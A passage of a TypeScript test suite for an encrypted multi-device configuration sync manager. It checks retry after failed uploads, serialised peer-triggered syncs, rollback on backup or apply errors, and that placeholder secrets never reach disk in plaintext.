    expect(vault.store.get(`secrets\0${encodeSyncItemId('provider-key:openai')}`)?.deleted).toBe(
      true,
    )
    expect(vault.store.get(`secrets\0${encodeSyncItemId('ssh-secret:cred-prod')}`)?.deleted).toBe(
      true,
    )
    expect(vault.store.get(`secrets\0${encodeSyncItemId('service:own-relay-key')}`)?.deleted).toBe(
      true,
    )
    expect(
      vault.store.get(`hosts-network\0${encodeSyncItemId('ssh-bookmark:ssh-edge')}`)?.deleted,
    ).toBe(true)
    // A project that is not here any more may still be on the other computers.
    expect(vault.store.get(`tasks-board\0${encodeSyncItemId(cnTaskId)}`)?.deleted).toBe(false)

    const delB = await managerB.sync()
    expect(delB.status).toBe('ok')
    expect(adapterB.memories.has('global:pref-v1')).toBe(false)
    expect(adapterB.memories.has(cnProjectMemId)).toBe(false)
    expect(adapterB.memories.has(botMemId)).toBe(true)
    expect(adapterB.secretsVault?.providerKeys?.openai).toBeUndefined()
    expect(adapterB.secretsVault?.sshSecrets?.['cred-prod']).toBeUndefined()
    expect(adapterB.secretsVault?.ownRelayKey).toBeNull()
    expect(adapterB.hostsNetwork?.sshBookmarks).toEqual([])
    expect(adapterB.tasksBoard.has(cnTaskId)).toBe(true)
  })

  it('retains pending upload state across failed PUT network errors and manager restarts for both items and settings', async () => {
    const dirA = await makeTempDir('kettu-sync-retry-a-')
    const dirB = await makeTempDir('kettu-sync-retry-b-')
    const vault = new FakeSyncVaultServer()
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    const adapterA = new InMemoryHostAdapter()
    const adapterB = new InMemoryHostAdapter()

    adapterA.settings = { appearance: { theme: 'dark', zoom: 0 } }
    adapterA.commandsRoles.set('command:sample', {
      id: 'sample',
      kind: 'command',
      name: 'sample',
      content: 'v1',
    })

    let failNextItemPut = false
    let failNextSettingsPut = false
    let itemPutAttempts = 0
    const flakyBackend: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
      put: async (params) => {
        if (params.domain === 'commands-roles') {
          itemPutAttempts += 1
          if (failNextItemPut) {
            failNextItemPut = false
            throw new Error('ECONNRESET during item PUT')
          }
        }
        if (params.domain === 'settings' && failNextSettingsPut) {
          failNextSettingsPut = false
          throw new Error('ECONNRESET during settings PUT')
        }
        return vault.put(params)
      },
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc-retry',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: flakyBackend,
      adapter: adapterA,
      requireExecutableGate: false,
    })
    const { recoveryCode } = await managerA.initializeNewKey()
    expect((await managerA.sync()).status).toBe('ok')
    expect(itemPutAttempts).toBe(1)

    const managerB = new ConfigSyncManager({
      accountId: 'acc-retry',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      requireExecutableGate: false,
    })
    await managerB.importRecoveryCode(recoveryCode)
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.commandsRoles.get('command:sample')?.content).toBe('v1')
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('dark')

    // 1. Edit existing item & settings locally; inject a network error on PUT, then recover and retry.
    adapterA.commandsRoles.set('command:sample', {
      id: 'sample',
      kind: 'command',
      name: 'sample',
      content: 'v2 offline edit',
    })
    ;(adapterA.settings.appearance as Record<string, unknown>).theme = 'light'
    failNextItemPut = true
    failNextSettingsPut = true

    const failedRun1 = await managerA.sync()
    expect(failedRun1.status).toBe('error')
    expect(failedRun1.error).toContain('ECONNRESET')

    // Settings PUT failed first; next run retries settings (now ok) and hits item PUT failure.
    const failedRun2 = await managerA.sync()
    expect(failedRun2.status).toBe('error')
    expect(failedRun2.error).toContain('ECONNRESET')

    // Same manager instance must retry the failed item PUT on the very next sync.
    const sameManagerRecovered = await managerA.sync()
    expect(sameManagerRecovered.status).toBe('ok')
    expect(sameManagerRecovered.pushed).toBeGreaterThanOrEqual(1)
    expect((await managerA.sync()).pushed).toBe(0)

    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.commandsRoles.get('command:sample')?.content).toBe('v2 offline edit')
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('light')

    // Reconstructing managerA from disk after a failed PUT must also preserve pendingUpload and retry.
    adapterA.commandsRoles.set('command:sample', {
      id: 'sample',
      kind: 'command',
      name: 'sample',
      content: 'v2b across restart',
    })
    failNextItemPut = true
    expect((await managerA.sync()).status).toBe('error')

    const managerARestarted = new ConfigSyncManager({
      accountId: 'acc-retry',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: flakyBackend,
      adapter: adapterA,
      requireExecutableGate: false,
    })
    const recoveredRun = await managerARestarted.sync()
    expect(recoveredRun.status).toBe('ok')
    expect(recoveredRun.pushed).toBe(1)

    // Subsequent sync is idempotent once remote confirms v2b.
    expect((await managerARestarted.sync()).pushed).toBe(0)

    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.commandsRoles.get('command:sample')?.content).toBe('v2b across restart')

    // 2. Also verify a legacy state.json lacking pendingUpload (checksum !== baseChecksum) self-heals.
    adapterA.commandsRoles.set('command:sample', {
      id: 'sample',
      kind: 'command',
      name: 'sample',
      content: 'v3 legacy stuck',
    })
    failNextItemPut = true
    expect((await managerARestarted.sync()).status).toBe('error')

    const statePath = join(dirA, 'state.json')
    const rawState = JSON.parse(await readFile(statePath, 'utf8')) as {
      items: Record<string, { pendingUpload?: boolean }>
    }
    for (const entry of Object.values(rawState.items)) {
      delete entry.pendingUpload
    }
    await writeFile(statePath, `${JSON.stringify(rawState, null, 2)}\n`, 'utf8')

    const managerALegacy = new ConfigSyncManager({
      accountId: 'acc-retry',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: flakyBackend,
      adapter: adapterA,
      requireExecutableGate: false,
    })
    const healedRun = await managerALegacy.sync()
    expect(healedRun.status).toBe('ok')
    expect(healedRun.pushed).toBe(1)

    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.commandsRoles.get('command:sample')?.content).toBe('v3 legacy stuck')
  })

  it('guards unified sync and peer notifications when isSyncEnabled returns false', async () => {
    const dir = await makeTempDir('kettu-sync-disabled-mgr-')
    const vault = new FakeSyncVaultServer()
    const keyStore = new InMemorySyncKeyStore()
    const adapter = new InMemoryHostAdapter()
    let enabled = false
    let backendCalls = 0
    const spyBackend: SyncStorageBackend = {
      id: vault.id,
      status: async () => {
        backendCalls += 1
        return vault.status()
      },
      list: async (params) => {
        backendCalls += 1
        return vault.list(params)
      },
      get: async (domain, itemId) => {
        backendCalls += 1
        return vault.get(domain, itemId)
      },
      put: async (params) => {
        backendCalls += 1
        return vault.put(params)
      },
      delete: async (params) => {
        backendCalls += 1
        return vault.delete(params)
      },
      reset: async () => {
        backendCalls += 1
        return vault.reset()
      },
    }

    const manager = new ConfigSyncManager({
      accountId: 'acc-guard',
      deviceId: 'dev-b',
      dataDir: dir,
      keyStore,
      backend: spyBackend,
      adapter,
      isSyncEnabled: () => enabled,
    })
    await manager.initializeNewKey()

    const disabledSync = await manager.sync()
    expect(disabledSync.status).toBe('disabled')
    const disabledPeer = await manager.handlePeerNotification({
      accountId: 'acc-guard',
      sourceDeviceId: 'dev-a',
      vaultGeneration: 1,
      changes: [],
      sentAt: Date.now(),
    })
    expect(disabledPeer).toBeNull()
    expect(backendCalls).toBe(0)

    enabled = true
    const enabledSync = await manager.sync()
    expect(enabledSync.status).toBe('ok')
    expect(backendCalls).toBeGreaterThan(0)
  })

  it('never persists plaintext secrets in state.json or backups across sync, restart retry, conflicts, pendingApply, and scrubs legacy state.json on load', async () => {
    const dirA = await makeTempDir('kettu-sync-secret-disk-a-')
    const dirB = await makeTempDir('kettu-sync-secret-disk-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_500_000_000

    const sshPrivateKey =
      '-----BEGIN OPENSSH PRIVATE KEY-----\nTOPSECRET_SSH_KEY_MATERIAL_999\n-----END OPENSSH PRIVATE KEY-----'
    const sshPassphrase = 'ultra-secret-passphrase-888'
    const providerKeyV1 = 'sk-openai-super-secret-v1-1111111111'
    const providerKeyV2A = 'sk-openai-super-secret-v2A-222222222'
    const providerKeyV2B = 'sk-openai-super-secret-v2B-333333333'
    const relayKey = 'krk_super_secret_relay_access_key_777'
    const cfToken = 'cf_super_secret_api_token_666'
    const pendingSecret = 'ssh-pending-apply-password-555'

    const allSecrets = [
      'TOPSECRET_SSH_KEY_MATERIAL_999',
      sshPassphrase,
      providerKeyV1,
      providerKeyV2A,
      providerKeyV2B,
      relayKey,
      cfToken,
      pendingSecret,
    ]

    const assertNoPlaintextOnDisk = async (dir: string): Promise<void> => {
      const stateRaw = await readFile(join(dir, 'state.json'), 'utf8')
      for (const secret of allSecrets) {
        expect(stateRaw).not.toContain(secret)
      }
      const parsedState = JSON.parse(stateRaw) as {
        items: Record<string, { record: { domain: string; value: unknown } }>
        conflicts: Array<{ domain: string; localValue: unknown; remoteValue: unknown }>
      }
      for (const entry of Object.values(parsedState.items)) {
        if (entry.record.domain === 'secrets') {
          expect(entry.record.value).toBeNull()
        }
      }
      for (const conflict of parsedState.conflicts) {
        if (conflict.domain === 'secrets') {
          expect(conflict.localValue).toBeNull()
          expect(conflict.remoteValue).toBeNull()
        }
      }
      const backupDir = join(dir, 'backups')
      const backupFiles = await readdir(backupDir).catch(() => [] as string[])
      for (const file of backupFiles) {
        const content = await readFile(join(backupDir, file), 'utf8')
        for (const secret of allSecrets) {
          expect(content).not.toContain(secret)
        }
      }
    }

    const adapterA = new InMemoryHostAdapter()
    adapterA.settings = { appearance: { theme: 'dark', zoom: 1 } }
    adapterA.secretsVault = {
      providerKeys: { openai: providerKeyV1 },
      sshSecrets: {
        'cred-1': { privateKey: sshPrivateKey, passphrase: sshPassphrase },
      },
      ownRelayKey: relayKey,
      cloudflareToken: cfToken,
    }
    const adapterB = new InMemoryHostAdapter()

    let failNextSecretPut = false
    const flakyBackendA: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      delete: (params) => vault.delete(params),
      reset: () => vault.reset(),
      put: async (params) => {
        if (params.domain === 'secrets' && failNextSecretPut) {
          failNextSecretPut = false
          throw new Error('ECONNRESET on secret PUT')
        }
        return vault.put(params)
      },
    }

    const domains: ConfigSyncDomain[] = ['settings', 'secrets']
    const managerA = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: flakyBackendA,
      adapter: adapterA,
      enabledDomains: domains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: domains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // 1. Initial sync writes metadata/checksums only to state.json and zero plaintext secrets on disk.
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.secretsVault?.providerKeys?.openai).toBe(providerKeyV1)
    expect(adapterB.secretsVault?.sshSecrets?.['cred-1']?.privateKey).toBe(sshPrivateKey)
    expect(adapterB.secretsVault?.sshSecrets?.['cred-1']?.passphrase).toBe(sshPassphrase)
    expect(adapterB.secretsVault?.ownRelayKey).toBe(relayKey)
    expect(adapterB.secretsVault?.cloudflareToken).toBe(cfToken)
    await assertNoPlaintextOnDisk(dirA)
    await assertNoPlaintextOnDisk(dirB)

    // 2. Failed secret PUT + restart: state.json still holds zero plaintext, and restarted manager
    //    rehydrates the live local secret and completes the pending upload.
    adapterA.secretsVault!.providerKeys!.openai = providerKeyV2A
    failNextSecretPut = true
    expect((await managerA.sync()).status).toBe('error')
    await assertNoPlaintextOnDisk(dirA)

    const managerARestarted = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: flakyBackendA,
      adapter: adapterA,
      enabledDomains: domains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const retryRes = await managerARestarted.sync()
    expect(retryRes.status).toBe('ok')
    expect(retryRes.pushed).toBe(1)
    await assertNoPlaintextOnDisk(dirA)

    // 3. Concurrent conflict on a secret across restart: conflict payloads are encrypted at rest
    //    in state.json, decrypt cleanly after restart, and scrub once resolved.
    adapterB.secretsVault!.providerKeys!.openai = providerKeyV2B
    const conflictSyncB = await managerB.sync()
    expect(conflictSyncB.status).toBe('ok')
    expect(conflictSyncB.conflicts).toHaveLength(1)
    await assertNoPlaintextOnDisk(dirB)

    const managerBRestarted = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: domains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const conflictsAfterRestart = await managerBRestarted.listConflicts()
    expect(conflictsAfterRestart).toHaveLength(1)
    expect(conflictsAfterRestart[0]?.localValue).toEqual({
      kind: 'provider_key',
      providerId: 'openai',
      apiKey: providerKeyV2B,
    })
    expect(conflictsAfterRestart[0]?.remoteValue).toEqual({
      kind: 'provider_key',
      providerId: 'openai',
      apiKey: providerKeyV2A,
    })

    await managerBRestarted.resolveConflict(conflictsAfterRestart[0]!.id, 'remote')
    expect(adapterB.secretsVault?.providerKeys?.openai).toBe(providerKeyV2A)
    await assertNoPlaintextOnDisk(dirB)
    const stateAfterResolve = JSON.parse(await readFile(join(dirB, 'state.json'), 'utf8')) as {
      conflicts: Array<{ resolved: boolean; encryptedValues?: string }>
    }
    expect(stateAfterResolve.conflicts[0]?.resolved).toBe(true)
    expect(stateAfterResolve.conflicts[0]?.encryptedValues).toBeUndefined()

    // 4. Pending-apply secret failure across restart: encrypted at rest, decrypted & applied on retry.
    adapterA.secretsVault!.sshSecrets!['cred-pending'] = { password: pendingSecret }
    expect((await managerARestarted.sync()).status).toBe('ok')

    let failPendingSecretApply = true
    const wrappingAdapterB: LocalSyncAdapter = {
      readLocalInput: () => adapterB.readLocalInput(),
      restoreBackupState: (s) => adapterB.restoreBackupState(s),
      applyRemoteChanges: async (batch) => {
        if (
          failPendingSecretApply &&
          batch.upserts.some(
            (u) => u.domain === 'secrets' && u.itemId === 'ssh-secret:cred-pending',
          )
        ) {
          failPendingSecretApply = false
          return {
            upserts: [
              {
                domain: 'secrets',
                itemId: 'ssh-secret:cred-pending',
                status: 'failed',
                reason: 'keychain_locked',
              },
            ],
          }
        }
        return adapterB.applyRemoteChanges(batch)
      },
    }
    const managerBPending = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: wrappingAdapterB,
      enabledDomains: domains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    expect((await managerBPending.sync()).status).toBe('ok')
    expect(adapterB.secretsVault?.sshSecrets?.['cred-pending']).toBeUndefined()
    await assertNoPlaintextOnDisk(dirB)

    const managerBPendingRestarted = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: vault,
      adapter: wrappingAdapterB,
      enabledDomains: domains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    expect((await managerBPendingRestarted.sync()).status).toBe('ok')
    expect(adapterB.secretsVault?.sshSecrets?.['cred-pending']?.password).toBe(pendingSecret)
    await assertNoPlaintextOnDisk(dirB)

    // 5. Legacy state.json migration: plaintext secrets entries and conflicts on disk are scrubbed
    //    immediately on load (even before sync(), and even when the key store is locked).
    const legacyDir = await makeTempDir('kettu-sync-legacy-scrub-')
    const legacyStatePath = join(legacyDir, 'state.json')
    const legacyPayload = {
      version: 1,
      vaultGeneration: 1,
      cursor: 5,
      lamport: 10,
      lastSyncAt: 1_700_000_000_000,
      usedBytes: 128,
      quotaBytes: 1024,
      settingsGroups: {},
      items: {
        'secrets\0ssh-secret:legacy-cred': {
          etag: 'e-legacy',
          revision: 5,
          record: {
            domain: 'secrets',
            itemId: 'ssh-secret:legacy-cred',
            value: {
              kind: 'ssh_secret',
              credentialId: 'legacy-cred',
              secret: { privateKey: sshPrivateKey, passphrase: sshPassphrase },
            },
            checksum: 'abc123',
            baseChecksum: 'abc123',
            lamport: 10,
            updatedAt: 1_700_000_000_000,
            deviceId: 'dev-a',
            deleted: false,
            deletedAt: null,
            tombstoneExpiresAt: null,
          },
        },
      },
      conflicts: [
        {
          id: 'conflict_legacy_1',
          domain: 'secrets',
          itemId: 'provider-key:openai',
          detectedAt: 1_700_000_000_000,
          localUpdatedAt: 1_700_000_000_000,
          remoteUpdatedAt: 1_700_000_000_000,
          localDeviceId: 'dev-b',
          remoteDeviceId: 'dev-a',
          localValue: { kind: 'provider_key', providerId: 'openai', apiKey: providerKeyV2B },
          remoteValue: { kind: 'provider_key', providerId: 'openai', apiKey: providerKeyV2A },
          localChecksum: 'chk-b',
          remoteChecksum: 'chk-a',
          resolved: false,
        },
      ],
      stagedExecutables: {},
    }
    await writeFile(legacyStatePath, `${JSON.stringify(legacyPayload, null, 2)}\n`, 'utf8')

    // Load with unlocked keyStore: plaintext item is scrubbed to null; unresolved conflict is
    // re-encrypted on disk and remains resolvable.
    const legacyManager = new ConfigSyncManager({
      accountId: 'acc-secret-disk',
      deviceId: 'dev-b',
      dataDir: legacyDir,
      keyStore: keyStoreB,
      backend: vault,
      adapter: adapterB,
      enabledDomains: domains,
      requireExecutableGate: false,
    })
    await legacyManager.getStatus()
    await assertNoPlaintextOnDisk(legacyDir)
    const migratedConflicts = await legacyManager.listConflicts()
    expect(migratedConflicts).toHaveLength(1)
    expect(migratedConflicts[0]?.remoteValue).toEqual({
      kind: 'provider_key',
      providerId: 'openai',
      apiKey: providerKeyV2A,
    })

    // Also verify scrubbing works immediately on load even when the keyStore is locked (no key).
    const lockedDir = await makeTempDir('kettu-sync-locked-scrub-')
    await writeFile(
      join(lockedDir, 'state.json'),
      `${JSON.stringify(legacyPayload, null, 2)}\n`,
      'utf8',
    )
    const lockedManager = new ConfigSyncManager({
      accountId: 'acc-locked',
      deviceId: 'dev-b',
      dataDir: lockedDir,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterB,
      enabledDomains: domains,
      requireExecutableGate: false,
    })
    const lockedStatus = await lockedManager.getStatus()
    expect(lockedStatus.state).toBe('locked')
    await assertNoPlaintextOnDisk(lockedDir)
  })

  it('serializes overlapping peer-triggered syncs, coalesces mid-run notifications, and never emits DELETE tombstones for newly pulled items', async () => {
    const dirA = await makeTempDir('kettu-sync-peer-race-a-')
    const dirB = await makeTempDir('kettu-sync-peer-race-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_600_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:seed', {
      id: 'seed',
      kind: 'command',
      name: 'seed',
      content: 'Initial seeded command',
    })
    const adapterB = new InMemoryHostAdapter()

    let listCallsB = 0
    let activeSyncsB = 0
    let maxConcurrentSyncsB = 0
    const deleteCallsB: Array<{ domain: ConfigSyncDomain; itemId: string }> = []
    const instrumentedBackendB: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: async (params) => {
        listCallsB += 1
        activeSyncsB += 1
        maxConcurrentSyncsB = Math.max(maxConcurrentSyncsB, activeSyncsB)
        try {
          return await vault.list(params)
        } finally {
          activeSyncsB -= 1
        }
      },
      get: (domain, itemId) => vault.get(domain, itemId),
      put: (params) => vault.put(params),
      delete: async (params) => {
        deleteCallsB.push({ domain: params.domain, itemId: params.itemId })
        return vault.delete(params)
      },
      reset: () => vault.reset(),
    }

    let pauseApplyGate: {
      entered: Promise<void>
      markEntered: () => void
      release: () => void
    } | null = null
    const wrappingAdapterB: LocalSyncAdapter = {
      readLocalInput: () => adapterB.readLocalInput(),
      restoreBackupState: (s) => adapterB.restoreBackupState(s),
      applyRemoteChanges: async (batch) => {
        if (pauseApplyGate && batch.upserts.some((u) => u.itemId === 'command:pulled-x')) {
          const gate = pauseApplyGate
          pauseApplyGate = null
          gate.markEntered()
          await gate.entered
        }
        return adapterB.applyRemoteChanges(batch)
      },
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc-peer-race',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-peer-race',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: instrumentedBackendB,
      adapter: wrappingAdapterB,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // Establish baseline so Device B is no longer in bootstrap mode.
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    const baselineCursor = (await managerB.getStatus()).cursor
    expect(baselineCursor).toBeGreaterThan(0)
    listCallsB = 0

    // Device A publishes new item X, and a change, for which Device B takes a snapshot.
    adapterA.commandsRoles.set('command:seed', {
      id: 'seed',
      kind: 'command',
      name: 'seed',
      content: 'Changed seeded command',
    })
    adapterA.commandsRoles.set('command:pulled-x', {
      id: 'pulled-x',
      kind: 'command',
      name: 'pulled-x',
      content: 'Created on Device A',
    })
    expect((await managerA.sync()).status).toBe('ok')

    // Suspend Device B in createBackup() and then in applyRemoteChanges() while pulling X.
    let releaseBackup!: () => void
    const backupResume = new Promise<void>((resolve) => {
      releaseBackup = resolve
    })
    let markBackupEntered!: () => void
    const backupEntered = new Promise<void>((resolve) => {
      markBackupEntered = resolve
    })
    let releaseApply!: () => void
    const applyResume = new Promise<void>((resolve) => {
      releaseApply = resolve
    })
    let markApplyEntered!: () => void
    const applyEntered = new Promise<void>((resolve) => {
      markApplyEntered = resolve
    })
    pauseApplyGate = {
      entered: applyResume,
      markEntered: markApplyEntered,
      release: releaseApply,
    }

    const origCreateBackup = SyncBackupStore.prototype.createBackup
    let pausedBackupOnce = false
    const backupSpy = vi
      .spyOn(SyncBackupStore.prototype, 'createBackup')
      .mockImplementation(async function (this: SyncBackupStore<ExportedSyncItems>, params) {
        if (!pausedBackupOnce && params.reason === 'pre-sync-apply') {
          pausedBackupOnce = true
          markBackupEntered()
          await backupResume
        }
        return origCreateBackup.call(this, params)
      })

    try {
      const runA = managerB.sync()
      await backupEntered

      // Cursor and local state must not advance before backup & apply succeed.
      expect((await managerB.getStatus()).cursor).toBe(baselineCursor)

      // Device A publishes item Y while Run A is paused inside createBackup(), and delivers two
      // peer notifications concurrently.
      adapterA.commandsRoles.set('command:pulled-y', {
        id: 'pulled-y',
        kind: 'command',
        name: 'pulled-y',
        content: 'Published mid-run',
      })
      expect((await managerA.sync()).status).toBe('ok')

      const notif = (rev: number): SyncPeerChangeNotification => ({
        accountId: 'acc-peer-race',
        sourceDeviceId: 'dev-a',
        vaultGeneration: 1,
        changes: [
          {
            domain: 'commands-roles',
            itemId: encodeSyncItemId('command:pulled-y'),
            revision: rev,
            deleted: false,
            updatedAt: clock,
          },
        ],
        sentAt: clock,
      })
      const peer1 = managerB.handlePeerNotification(notif(10))
      const peer2 = managerB.handlePeerNotification(notif(11))

      // Neither peer notification may overlap with Run A.
      await new Promise((resolve) => setTimeout(resolve, 20))
      expect(listCallsB).toBe(1)
      expect(deleteCallsB).toEqual([])

      // Resume createBackup(), then pause inside applyRemoteChanges() and send a third peer signal.
      releaseBackup()
      await applyEntered
      expect((await managerB.getStatus()).cursor).toBe(baselineCursor)
      const peer3 = managerB.handlePeerNotification(notif(12))

      await new Promise((resolve) => setTimeout(resolve, 20))
      expect(listCallsB).toBe(1)
      expect(deleteCallsB).toEqual([])

      // Release applyRemoteChanges() and await Run A + all three coalesced peer promises.
      releaseApply()
      const [resA, resPeer1, resPeer2, resPeer3] = await Promise.all([runA, peer1, peer2, peer3])
      expect(resA.status).toBe('ok')
      expect(resA.pulled).toBe(2)
      expect(resA.deleted).toBe(0)
      expect(resPeer1?.status).toBe('ok')
      expect(resPeer1).toEqual(resPeer2)
      expect(resPeer2).toEqual(resPeer3)

      // Exactly 2 sync runs occurred (Run A + 1 coalesced trailing sync), never overlapping.
      expect(maxConcurrentSyncsB).toBe(1)
      expect(listCallsB).toBe(2)
      expect(deleteCallsB).toEqual([])
      expect(adapterB.commandsRoles.has('command:pulled-x')).toBe(true)
      expect(adapterB.commandsRoles.has('command:pulled-y')).toBe(true)

      // Both items remain live (not tombstoned) in the cloud vault.
      const remoteX = await vault.get('commands-roles', encodeSyncItemId('command:pulled-x'))
      const remoteY = await vault.get('commands-roles', encodeSyncItemId('command:pulled-y'))
      expect(remoteX && !remoteX.deleted).toBe(true)
      expect(remoteY && !remoteY.deleted).toBe(true)

      // Genuine local deletion AFTER successful apply still propagates cleanly.
      adapterB.commandsRoles.delete('command:pulled-x')
      const delSync = await managerB.sync()
      expect(delSync.status).toBe('ok')
      expect(delSync.deleted).toBe(1)
      expect(deleteCallsB).toHaveLength(1)
      const remoteXAfterDelete = await vault.get(
        'commands-roles',
        encodeSyncItemId('command:pulled-x'),
      )
      expect(remoteXAfterDelete?.deleted).toBe(true)
    } finally {
      backupSpy.mockRestore()
    }
  })

  it('does not commit pulled items or advance cursor when createBackup() or applyRemoteChanges() throws, and preserves deferred pendingApply', async () => {
    const dirA = await makeTempDir('kettu-sync-postpull-err-a-')
    const dirB = await makeTempDir('kettu-sync-postpull-err-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    const keyStoreA = new InMemorySyncKeyStore()
    const keyStoreB = new InMemorySyncKeyStore()
    let clock = 1_700_700_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.commandsRoles.set('command:base', {
      id: 'base',
      kind: 'command',
      name: 'base',
      content: 'Base command',
    })
    const adapterB = new InMemoryHostAdapter()

    const deleteCallsB: Array<{ domain: ConfigSyncDomain; itemId: string }> = []
    const instrumentedBackendB: SyncStorageBackend = {
      id: vault.id,
      status: () => vault.status(),
      list: (params) => vault.list(params),
      get: (domain, itemId) => vault.get(domain, itemId),
      put: (params) => vault.put(params),
      delete: async (params) => {
        deleteCallsB.push({ domain: params.domain, itemId: params.itemId })
        return vault.delete(params)
      },
      reset: () => vault.reset(),
    }

    let throwOnApply = false
    let deferItemId: string | null = null
    const flakyAdapterB: LocalSyncAdapter = {
      readLocalInput: () => adapterB.readLocalInput(),
      restoreBackupState: (s) => adapterB.restoreBackupState(s),
      applyRemoteChanges: async (batch) => {
        if (throwOnApply) {
          throw new Error('local adapter write failed')
        }
        if (deferItemId && batch.upserts.some((u) => u.itemId === deferItemId)) {
          const deferredUpserts = batch.upserts.filter((u) => u.itemId === deferItemId)
          const normalUpserts = batch.upserts.filter((u) => u.itemId !== deferItemId)
          await adapterB.applyRemoteChanges({
            settings: batch.settings,
            upserts: normalUpserts,
            deletes: batch.deletes,
          })
          return {
            upserts: [
              ...normalUpserts.map((u) => ({
                domain: u.domain,
                itemId: u.itemId,
                status: 'applied' as const,
              })),
              ...deferredUpserts.map((u) => ({
                domain: u.domain,
                itemId: u.itemId,
                status: 'deferred' as const,
                reason: 'unmapped_project',
              })),
            ],
          }
        }
        return adapterB.applyRemoteChanges(batch)
      },
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc-postpull-err',
      deviceId: 'dev-a',
      dataDir: dirA,
      keyStore: keyStoreA,
      backend: vault,
      adapter: adapterA,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc-postpull-err',
      deviceId: 'dev-b',
      dataDir: dirB,
      keyStore: keyStoreB,
      backend: instrumentedBackendB,
      adapter: flakyAdapterB,
      enabledDomains: ['commands-roles'],
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    const baselineCursor = (await managerB.getStatus()).cursor

    // Device A adds item X, and changes one, for which Device B takes a snapshot.
    adapterA.commandsRoles.set('command:base', {
      id: 'base',
      kind: 'command',
      name: 'base',
      content: 'Changed base command',
    })
    adapterA.commandsRoles.set('command:item-x', {
      id: 'item-x',
      kind: 'command',
      name: 'item-x',
      content: 'Must survive backup and apply failures',
    })
    expect((await managerA.sync()).status).toBe('ok')

    // 1. Fail backupStore.createBackup() on Run A -> cursor stays at baseline, no DELETE emitted.
    const origCreateBackup = SyncBackupStore.prototype.createBackup
    let failNextBackup = true
    const backupSpy = vi
      .spyOn(SyncBackupStore.prototype, 'createBackup')
      .mockImplementation(async function (this: SyncBackupStore<ExportedSyncItems>, params) {
        if (failNextBackup) {
          failNextBackup = false
          throw new Error('ENOSPC during backup')
        }
